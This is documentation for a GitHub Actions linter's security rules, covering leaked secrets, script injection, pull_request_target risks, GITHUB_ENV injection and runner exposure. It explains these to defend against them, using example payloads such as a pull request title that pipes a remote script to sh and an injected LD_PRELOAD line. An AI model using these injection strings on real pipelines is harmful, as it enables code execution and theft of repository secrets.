# security

Group of rules checking permissions and secrets in workflows and actions.

## Rules

```yaml
version: '3'
rules:
  security:
    workflow_permissions_required: workflow-or-job
    workflow_permissions_write_allowed: ['pull-requests', 'checks', 'statuses', 'security-events']
    workflow_secrets_inherit_allowed_for: []
    workflow_run_no_env_dump: true
    workflow_run_no_xtrace_with_secrets: true
    workflow_run_no_secrets_interpolation: true
    workflow_run_no_secret_transform: true
    workflow_run_no_unmasked_secret_output: true
    workflow_run_no_credentials_print: true
    action_run_no_env_dump: true
    action_run_no_xtrace_with_secrets: true
    action_run_no_secrets_interpolation: true
    action_run_no_secret_transform: true
    action_run_no_unmasked_secret_output: true
    action_run_no_credentials_print: true
    workflow_run_no_untrusted_input_interpolation: true
    action_run_no_untrusted_input_interpolation: true
    workflow_privileged_trigger_no_pr_code_run: true
    workflow_on_workflow_run_no_pr_code_run: true
    workflow_privileged_trigger_no_artifact_in_github_env: true
    workflow_untrusted_trigger_no_self_hosted_runner: false
    workflow_checkout_no_persisted_credentials: false
    action_checkout_no_persisted_credentials: false
    warning_only:
      - workflow_permissions_required
      - workflow_permissions_write_allowed
      - workflow_secrets_inherit_allowed_for
      - workflow_run_no_env_dump
      # ... and the other workflow_run_no_* and action_run_no_* rules, except
      # workflow_run_no_untrusted_input_interpolation and action_run_no_untrusted_input_interpolation
```

In the default configuration, `workflow_run_no_untrusted_input_interpolation`, `action_run_no_untrusted_input_interpolation`,
`workflow_privileged_trigger_no_pr_code_run`, `workflow_on_workflow_run_no_pr_code_run` and
`workflow_privileged_trigger_no_artifact_in_github_env` are errors: each of their findings is a way to run code with
the secrets of the repository. The other rules are heuristics and are warnings. Add a rule to `warning_only` to make it
a warning.

|Rule|Description|Value|
|----|-----------|-----|
|workflow_permissions_required|Checks whether `permissions` are set explicitly, so the workflow does not rely on the default `GITHUB_TOKEN` permissions, which can grant write access. See [below](#workflow_permissions_required) for the possible values.|`bool` or `string`|
|workflow_permissions_write_allowed|Checks whether `permissions` set to `write` only the allowed scopes, globally or per workflow and job. `permissions: write-all` is never allowed. See [below](#workflow_permissions_write_allowed).|`[]string` or `map[string][]string`|
|workflow_secrets_inherit_allowed_for|Checks whether jobs calling a reusable workflow use `secrets: inherit`, which passes all the caller's secrets to the called workflow. It is allowed only for the called workflows in the list. See [below](#workflow_secrets_inherit_allowed_for).|`[]string`|
|workflow_run_no_env_dump, action_run_no_env_dump|Checks for commands that print all environment variables, e.g. `env`, `printenv`, `export -p` or `set`, in a step that uses secrets. See [below](#leaking-secrets-in-run).|`bool`|
|workflow_run_no_xtrace_with_secrets, action_run_no_xtrace_with_secrets|Checks for `set -x`, `set -o xtrace`, `bash -x` and a `shell` (or `defaults.run.shell`) with `-x`, which print every command with expanded variables, in a step that uses secrets.|`bool`|
|workflow_run_no_secrets_interpolation, action_run_no_secrets_interpolation|Checks for secrets put straight into the script with `${{ }}`, e.g. `${{ secrets.TOKEN }}`, instead of passing them in `env`. Works for any shell.|`bool`|
|workflow_run_no_secret_transform, action_run_no_secret_transform|Checks for secrets that are changed, e.g. with `base64`, `jq` or `${TOKEN:0:4}`, and printed: GitHub does not mask the result.|`bool`|
|workflow_run_no_unmasked_secret_output, action_run_no_unmasked_secret_output|Checks for values that GitHub does not mask, e.g. tokens obtained in the step, written to `GITHUB_OUTPUT`, `GITHUB_ENV` or `GITHUB_STATE` without `::add-mask::`.|`bool`|
|workflow_run_no_credentials_print, action_run_no_credentials_print|Checks for commands that print credentials, e.g. `aws ecr get-login-password` or `gh auth token`, when their output goes to the log instead of a variable or another command.|`bool`|
|workflow_run_no_untrusted_input_interpolation, action_run_no_untrusted_input_interpolation|Checks for data that anyone can set, e.g. the title of a pull request or the body of a comment, put straight into a `run` script or into the `script` of `actions/github-script` with `${{ }}`, which allows injecting code. See [below](#untrusted-input-in-run).|`bool`|
|workflow_privileged_trigger_no_pr_code_run|Checks for jobs in workflows triggered by `pull_request_target` or `issue_comment`, which have the repository's secrets and write permissions also for pull requests from forks, that check out the code of a pull request and then run it. See [below](#running-code-from-pull-requests).|`bool`|
|workflow_on_workflow_run_no_pr_code_run|Checks for jobs in workflows triggered by `workflow_run` after a workflow that runs for pull requests, which have the repository's secrets and write permissions, that check out the code of the triggering workflow run and then run it. See [below](#running-code-from-pull-requests-after-workflow_run).|`bool`|
|workflow_privileged_trigger_no_artifact_in_github_env|Checks for jobs in workflows triggered by `pull_request_target`, `issue_comment` or `workflow_run` after a workflow that runs for pull requests, that download an artifact and write data read from a file to `GITHUB_ENV` or `GITHUB_PATH`. See [below](#artifacts-in-github_env).|`bool`|
|workflow_untrusted_trigger_no_self_hosted_runner|Checks for jobs on self-hosted runners in workflows triggered by pull requests and comments, which anyone can make in a public repository. Disabled by default. See [below](#self-hosted-runners).|`bool` or `[]string`|
|workflow_checkout_no_persisted_credentials, action_checkout_no_persisted_credentials|Checks for `actions/checkout` without `persist-credentials: false`, which leaves the token in `.git/config` for every later step of the job and for artifacts with the working directory. Not reported when a later step needs the token, e.g. runs `git push`. Disabled by default. See [below](#credentials-persisted-by-actionscheckout).|`bool`|

### workflow_permissions_required

Job-level `permissions` override the workflow-level ones. `permissions: {}` counts as set: it removes all permissions from
`GITHUB_TOKEN`. Jobs calling a reusable workflow (`uses`) are checked too, as the caller job sets the token's permissions
for the called workflow.

|Value|Requires `permissions`|
|-----|-----------------------|
|`workflow-or-job` or `true`|At the top level of the workflow, or in every job when they are not set at the top level.|
|`workflow`|At the top level of the workflow.|
|`job`|In every job.|
|`false`|Nowhere: the rule is disabled.|

Jobs without `permissions` in one workflow are reported in one message, e.g. *jobs 'build' and 'test' should have
'permissions' defined, or the workflow should have them at the top level*.

### workflow_permissions_write_allowed

Lists the scopes that can be set to `write`, for example `contents`, `packages`, `id-token` or `pull-requests`. Any other
scope set to `write` is reported. `read`, `none`, `read-all` and `permissions: {}` are always allowed.
`permissions: write-all` is always reported, as it also grants scopes that GitHub adds in the future: list only the
scopes the job needs instead. An unknown scope in the configuration is a configuration error, to catch typos.

The value is either a list of scopes allowed in all workflows:

```yaml
    workflow_permissions_write_allowed: ['pull-requests', 'checks']
```

or a map with exceptions for workflows and jobs:

```yaml
    workflow_permissions_write_allowed:
      '*': ['pull-requests', 'checks']         # all workflows
      'release.yml': ['contents']              # all jobs in release.yml
      'publish.yml:docker': ['packages']       # job 'docker' in publish.yml
      'publish:sign': ['id-token']             # the extension can be left out
```

|Key|Scopes allowed in|
|---|-----------------|
|`'*'`|All workflows. It must be quoted, as a bare `*` has a special meaning in YAML.|
|workflow file name, with or without the extension|All jobs of the workflow, and its top-level `permissions`.|
|`workflow:job`|The job only.|

The scopes allowed for a job are the sum of the ones for `'*'`, its workflow and the job itself. The top-level `permissions`
of a workflow apply to all its jobs, so they are checked against `'*'` and the workflow's entry only: when only one job needs
a scope, set it in that job's `permissions` and add a `workflow:job` entry.

The default configuration allows `pull-requests`, `checks`, `statuses` and `security-events`. They let a job comment on
pull requests, report checks and statuses of commits, and upload code scanning results (e.g. SARIF from CodeQL or
gosec), but not change the code, publish packages or get cloud credentials.

### workflow_secrets_inherit_allowed_for

Each entry is compared with the job's `uses` field:

* an entry with `@` must match exactly, for example `my-org/workflows/.github/workflows/deploy.yml@v1`,
* an entry without `@` matches any ref, for example `my-org/workflows/.github/workflows/deploy.yml`,
* a local workflow is written as in `uses`, for example `./.github/workflows/deploy.yml`.

An empty list does not allow `secrets: inherit` at all. Instead of inheriting, pass only the secrets the called workflow needs:

```yaml
jobs:
  deploy:
    uses: ./.github/workflows/deploy.yml
    secrets:
      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
```

### Leaking secrets in run

GitHub replaces the values of secrets with `***` in logs. It does not mask values made from a secret, for example a
secret in base64 or a field of a JSON secret, nor credentials obtained while the job runs, for example a token from
`aws ecr get-login-password`. The `*_run_no_*` rules look for the ways these end up in the log.

A step uses secrets when its script or its `env` (or the job's or the workflow's `env`) refers to `secrets`,
`github.token` or an input whose name looks like a secret, or when it has an environment variable whose name looks like
a secret, for example `API_TOKEN` or `DB_PASSWORD`. Names containing `TOKEN`, `SECRET`, `PASSWORD`, `PASSWD`,
`PASSPHRASE`, `API_KEY`, `PRIVATE_KEY` or `CREDENTIAL` look like secrets.

|Rule|Reported|Not reported|
|----|--------|------------|
|`run_no_env_dump`|`env`, `printenv \| sort`|`env > env.txt`, `printenv HOME`, `env FOO=bar ./script.sh`, `env \| wc -l`|
|`run_no_xtrace_with_secrets`|`set -x`, `set -euxo pipefail`, `shell: bash -x {0}`|`set +x`, `set -euo pipefail`, `set -x` in a step without secrets|
|`run_no_secrets_interpolation`|`./deploy.sh --token "${{ secrets.TOKEN }}"`|`./deploy.sh --token "$TOKEN"` with `TOKEN: ${{ secrets.TOKEN }}` in `env`|
|`run_no_secret_transform`|`echo "$TOKEN" \| base64`, `echo "$CREDS" \| jq -r .password`, `echo "${TOKEN:0:4}"`|`echo "$TOKEN" \| base64 -d \| docker login --password-stdin`, `curl -H "Authorization: Bearer $TOKEN" ... \| jq`|
|`run_no_unmasked_secret_output`|`TOKEN=$(./get-token.sh)` then `echo "token=$TOKEN" >> "$GITHUB_OUTPUT"`|the same with `echo "::add-mask::$TOKEN"` first; a secret as it is, e.g. `$DEPLOY_TOKEN` set to `${{ secrets.DEPLOY_TOKEN }}`|
|`run_no_credentials_print`|`aws ecr get-login-password`, `gh auth token`|`aws ecr get-login-password \| docker login --password-stdin ...`, `TOKEN=$(gh auth token)`|

Limitations:

* The rules are heuristics: scripts are split into commands, but not fully parsed as a shell would do it. Report false
  positives and missed cases as issues.
* Only scripts for `bash`, `sh` and similar shells are checked, apart from `run_no_secrets_interpolation`, which works
  for any shell.
* Scripts in separate files, e.g. `run: ./deploy.sh`, are not checked, nor are `eval` and variables referenced
  indirectly.
* Errors name the job and the step (its `id`, `name` or number), as they have no line numbers.

### Untrusted input in run

GitHub puts the value of a `${{ }}` expression into the script before the script is run. When the value can be set by
anyone, for example the title of a pull request from a fork, it can contain code, e.g. a title like
`"; curl https://example.com/x.sh | sh; echo "`. `workflow_run_no_untrusted_input_interpolation` and
`action_run_no_untrusted_input_interpolation` report such expressions in `run` (any shell) and in the `script` of
`actions/github-script`. Pass the value in `env` instead: an environment variable is not code.

```yaml
# reported
- run: echo "${{ github.event.pull_request.title }}"

# not reported
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "$TITLE"
```

These fields, and the objects that contain them (e.g. `toJSON(github.event)`), are reported, also inside functions
(e.g. `format()`) and with indexes (e.g. `github.event.commits[0].message`):

* `github.head_ref`
* `github.event.issue`, `github.event.pull_request` and `github.event.discussion`: `title` and `body`
* `github.event.comment.body`, `github.event.review.body`, `github.event.review_comment.body`
* `github.event.pull_request.head`: `ref`, `label`, `repo.default_branch`, `repo.description`, `repo.homepage`
* `github.event.pages.*.page_name`
* `github.event.commits.*` and `github.event.head_commit`: `message`, author's and committer's `name` and `email`
* `head_commit` of `github.event.merge_group` and `github.event.workflow_run`: `message`, author's `name` and `email`
* `github.event.workflow_run`: `head_branch`, `display_title`, `pull_requests.*.head.ref`

Fields that only people with write access can set, e.g. `github.event.pull_request.number`, `head.sha` or
`github.ref_name`, are not reported.

Limitations:

* Untrusted data passed on, e.g. in an output of a step (`steps.*.outputs`) or an input of an action or a reusable
  workflow (`inputs.*`), is not followed.
* `if` and `with` of other actions are not checked, as they are not run as code.

### Running code from pull requests

A workflow triggered by `pull_request` runs pull requests from forks without secrets and with a read-only
`GITHUB_TOKEN`. A workflow triggered by `pull_request_target` or `issue_comment` runs the version from the base
branch, with the secrets and, possibly, write permissions, for pull requests from forks too. It is safe as long as it
does not run code from the pull request. If it checks out that code and runs it, e.g. with `npm install` (which runs
the scripts from `package.json`), `make` or a local action, anyone can open a pull request with code that steals the
secrets and the token, e.g. the one that `actions/checkout` stores in `.git/config`, or pushes to the repository.

`workflow_privileged_trigger_no_pr_code_run` reports a job that:

1. checks out the code of a pull request, i.e. uses `actions/checkout` with `ref` or `repository` referring to the
   pull request (`github.event.pull_request.head.sha`, `head.ref`, `github.head_ref`, `refs/pull/...`,
   `head.repo.full_name`, ...), or runs `gh pr checkout` or `git fetch`, `git checkout` etc. with such a reference,
2. and then, in the same step or in a later one, runs a script with a command other than `cd`, `echo`, `printf`,
   `ls`, `pwd`, `true`, `git` or `gh`, or uses a local action (`uses: ./...`).

```yaml
# reported
on: pull_request_target
jobs:
  test:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm install && npm test
```

To fix it, run the code in a workflow triggered by `pull_request`. If the results need secrets or write
permissions, e.g. to comment on the pull request, upload them as an artifact and use them in a separate workflow
triggered by `workflow_run`, which does not run the code.

Limitations:

* Code run by other actions after the checkout, e.g. a `Dockerfile` built by `docker/build-push-action`, is not
  detected.
* A checkout of a reference from an output of a step, e.g. `ref: ${{ steps.pr.outputs.sha }}`, is not detected.
* Reusable workflows called from such workflows are not checked, as they do not know what calls them.
* A reference passed in `env` of the step, the job or the workflow is detected, e.g. `git fetch origin "$HEAD_REF"` or
  `ref: ${{ env.HEAD_REF }}` with `HEAD_REF: ${{ github.event.pull_request.head.ref }}`. A reference passed through
  another variable, e.g. `PR_REF: ${{ env.HEAD_REF }}`, is not.

### Running code from pull requests after workflow_run

A workflow triggered by `workflow_run` runs after another workflow, from the default branch, with the secrets and,
possibly, write permissions. When the other workflow runs for pull requests (`pull_request` or
`pull_request_target`), the triggering run can be for a pull request from a fork, and its code is as untrusted as in
[the case above](#running-code-from-pull-requests).

`workflow_on_workflow_run_no_pr_code_run` reports a job that checks out that code and then runs it, the same way as
`workflow_privileged_trigger_no_pr_code_run` does. The code of the run is referred to with
`github.event.workflow_run.head_sha`, `head_branch`, `head_commit.id` or `head_repository.full_name`, or with the
references to pull requests listed above.

```yaml
# reported, when the 'Tests' workflow runs on pull_request
on:
  workflow_run:
    workflows: [Tests]
    types: [completed]
jobs:
  coverage:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.workflow_run.head_sha }}
      - run: npm install && npm run coverage
```

The workflows in `workflow_run.workflows` are looked up by their `name`, or by their file name when they have no
`name`. Nothing is reported when none of them runs for pull requests, e.g. when they run on `push` only, or when they
are not found.

Using the results of the workflow run as data, e.g. downloading an artifact with a report and posting it as a comment,
is not reported: this is the safe way to give the results of tests of pull requests access to secrets. Running files
from such an artifact is not detected yet.

### Artifacts in GITHUB_ENV

A workflow triggered by `workflow_run` often downloads an artifact made by a workflow that ran for a pull request, e.g.
a file with the number of the pull request. Anyone can open a pull request from a fork and change what goes into the
artifact. When data from it is written to `GITHUB_ENV`, a line break in the data starts a new variable:

```
1
LD_PRELOAD=/tmp/evil.so
```

The variable is set for all the next steps of the job, which have the secrets, and `LD_PRELOAD`, `NODE_OPTIONS`,
`BASH_ENV` and similar variables let it run any code in them. A line written to `GITHUB_PATH` can put the attacker's
programs first in `PATH`.

`workflow_privileged_trigger_no_artifact_in_github_env` reports a job in a workflow triggered by `pull_request_target`,
`issue_comment` or `workflow_run` after a workflow that runs for pull requests, that:

1. downloads an artifact of another workflow run, i.e. uses `actions/download-artifact` with `run-id`,
   `dawidd6/action-download-artifact`, `actions/github-script` calling `downloadArtifact`, or runs `gh run download`,
2. and then writes data read from a file to `GITHUB_ENV` or `GITHUB_PATH`: with a command such as `cat`, `jq` or `sed`
   (`cat vars.env >> "$GITHUB_ENV"`), with a command substitution (`echo "PR=$(cat pr.txt)" >> "$GITHUB_ENV"`), or with
   a variable set from a file earlier in the script.

```yaml
# reported
- uses: actions/download-artifact@v4
  with:
    run-id: ${{ github.event.workflow_run.id }}
    github-token: ${{ github.token }}
- run: echo "PR_NUMBER=$(cat pr_number.txt)" >> "$GITHUB_ENV"

# not reported: the value is checked first
- run: |
    PR_NUMBER=$(cat pr_number.txt)
    [[ "$PR_NUMBER" =~ ^[0-9]+$ ]] || exit 1
    echo "PR_NUMBER=$PR_NUMBER" >> "$GITHUB_ENV"
```

A variable checked with `=~` in the same script is not reported. Writes of other values, e.g.
`echo "CACHE_ID=$(date +%V)" >> "$GITHUB_ENV"`, and writes before the artifact is downloaded are not reported.

Limitations:

* The linter does not know which files come from the artifact: a file from the repository read after the download,
  e.g. `$(cat .nvmrc)`, is reported too. Read such files before downloading the artifact.
* Other ways of checking the data, e.g. `case` or a separate script, are not recognised.
* Artifacts used in `GITHUB_OUTPUT` and then in `${{ }}` are not followed.

### Self-hosted runners

A GitHub-hosted runner is a new virtual machine for each job. A self-hosted runner usually stays after the job, and
has access to an internal network. In a public repository, anyone can open a pull request from a fork or write
a comment, so a workflow triggered by them runs code from anyone on the runner. The code can stay on the runner and
read the secrets of the next jobs, or attack the internal network. GitHub recommends not to use self-hosted runners
in public repositories.

The rule reports jobs on self-hosted runners in workflows triggered by `pull_request`, `pull_request_review`,
`pull_request_review_comment`, `pull_request_target`, `issue_comment`, or `workflow_run` after a workflow that runs
for pull requests. `workflow_dispatch` is not reported, as only people with write access can run it.

A runner is self-hosted when `runs-on` has the `self-hosted` label, which every self-hosted runner has, also in
`labels` of a map or in the values of a matrix variable, e.g. `runs-on: ${{ matrix.os }}`. A list adds the labels
and the groups of your runners, as `runs-on: [linux, gpu]` or `runs-on: { group: build-runners }` can be used
without `self-hosted`:

```yaml
workflow_untrusted_trigger_no_self_hosted_runner: true                       # the 'self-hosted' label
workflow_untrusted_trigger_no_self_hosted_runner: ['gpu', 'build-runners']   # ... and these labels and groups
```

The linter does not know whether the repository is public. In a private repository only people with access to it
can open pull requests and comment, and workflows from forks do not run by default, so self-hosted runners on these
events are common and safe there. That is why the rule is disabled (`false`) in the default configuration: enable
it in public repositories.

Self-hosted runners that are created for each job and removed after it, e.g. with Actions Runner Controller in
ephemeral mode, have the same labels and are reported too.

### Credentials persisted by actions/checkout

By default, `actions/checkout` writes the token it uses, usually `GITHUB_TOKEN`, to `.git/config` in the working
directory, so that later git commands can use it. Every later step of the job can then read the token: a script,
a third-party action, or a build tool run by the job. An artifact that uploads the working directory, e.g. with
`actions/upload-artifact` and `path: .`, contains it too, and anyone who can download the artifact can use the token
until the job ends.

```yaml
- uses: actions/checkout@v4
  with:
    persist-credentials: false
```

The rule reports `actions/checkout` steps where `persist-credentials` is missing or `true`. A value with an expression,
e.g. `${{ inputs.push }}`, is not reported, as it is not known.

A step is not reported when a later step of the same job can need the token: a script with a git command that
connects to the remote repository (`git push`, `git fetch`, `git pull`, `git ls-remote` or `git submodule`), or an
action that pushes with it (`stefanzweifel/git-auto-commit-action`, `EndBug/add-and-commit`). Most such jobs can set
`persist-credentials: false` too, and pass the token to the command, which limits it to the step that needs it.

The rule is disabled (`false`) in the default configuration, as most workflows do not set `persist-credentials`.
Enable it to require it, and it is a warning in the default `warning_only` list.
